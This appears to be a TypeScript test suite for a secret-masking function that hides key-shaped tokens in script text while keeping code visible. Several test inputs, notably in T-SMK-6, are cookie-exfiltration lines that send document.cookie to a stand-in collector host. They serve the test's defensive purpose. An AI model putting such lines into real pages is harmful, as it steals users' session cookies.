import { MASKED_VALUE, maskScriptSecrets } from "./script-mask";

function assert(condition: boolean, message: string): void {
  if (!condition) {
    throw new Error(message);
  }
}

// Synthetic key-shaped values, assembled so the source holds no key literal.
const TOKEN = ["ghp", "sampletoken0000"].join("_");
const PADDED_READ = "document.cookie+1234567890123456789";

function hides(script: string, label: string): string {
  const shown = maskScriptSecrets(script);
  assert(!shown.includes(TOKEN), `T-SMK ${label}: the key stays hidden`);
  assert(shown.includes(MASKED_VALUE), `T-SMK ${label}: the hidden value is marked`);
  return shown;
}

function keeps(script: string, code: string, label: string): string {
  const shown = maskScriptSecrets(script);
  assert(shown.includes(code), `T-SMK ${label}: the code "${code}" stays visible`);
  return shown;
}

// T-SMK-1: a known prefix after `key=` is still a key.
hides(`send('token=${TOKEN}')`, "1 assignment text");
keeps(`send('token=${TOKEN}')`, "token=", "1 assignment name");

// T-SMK-2: a quoted brace inside a template expression does not end the expression.
keeps(`send(\`\${'}'+${PADDED_READ}}\${'x'}\`)`, PADDED_READ, "2 quoted close brace");
hides(`send(\`\${'{'}${TOKEN}\`)`, "2 quoted open brace");

// T-SMK-3: a string inside a template expression is masked, the call around it is not.
const nested = hides(`send(\`\${fetch('${TOKEN}')}\`)`, "3 nested literal");
assert(nested.includes("fetch("), "T-SMK 3: the nested call stays visible");

// T-SMK-4: quotes inside comments do not open strings.
keeps(`/* ' */ send(${PADDED_READ}) /* ' */`, PADDED_READ, "4 block comment quote");
keeps(`// don't\nsend(${PADDED_READ})`, PADDED_READ, "4 line comment quote");
hides(`/* don't */ send('${TOKEN}')`, "4 comment before a key");

// T-SMK-5: a quote inside a regular expression does not open a string.
keeps(`const q = /'/; send(${PADDED_READ}); q.test('x')`, PADDED_READ, "5 regex quote");
hides(`x.replace(/"/g, '') + send('${TOKEN}')`, "5 regex then key");
// A division is not a regular expression.
keeps(`const half = total / 2; send(${PADDED_READ}) / 1`, PADDED_READ, "5 division");

// T-SMK-6: a URL's origin stays visible even when its host looks like a key.
const host = "https://a1b2c3d4e5f6g7h8i9j0k1l2.collector.example.test";
keeps(`fetch('${host}/?c=' + document.cookie)`, host, "6 key-shaped host");
keeps(`fetch(\`${host}/?c=\${document.cookie}\`)`, "${document.cookie}", "6 template read");

// T-SMK-7: a key in a comment is masked; code is never masked.
hides(`// ${TOKEN}\nrun()`, "7 key in comment");
keeps(`const ${"x".repeat(3)} = ${PADDED_READ};`, PADDED_READ, "7 code untouched");

// T-SMK-8: a script cut short keeps what it has.
hides(`send(\`\${fetch('${TOKEN}`, "8 unclosed nested");
keeps("send(`${document.cookie", "${document.cookie", "8 unclosed expression");

console.log("script-mask tests passed");
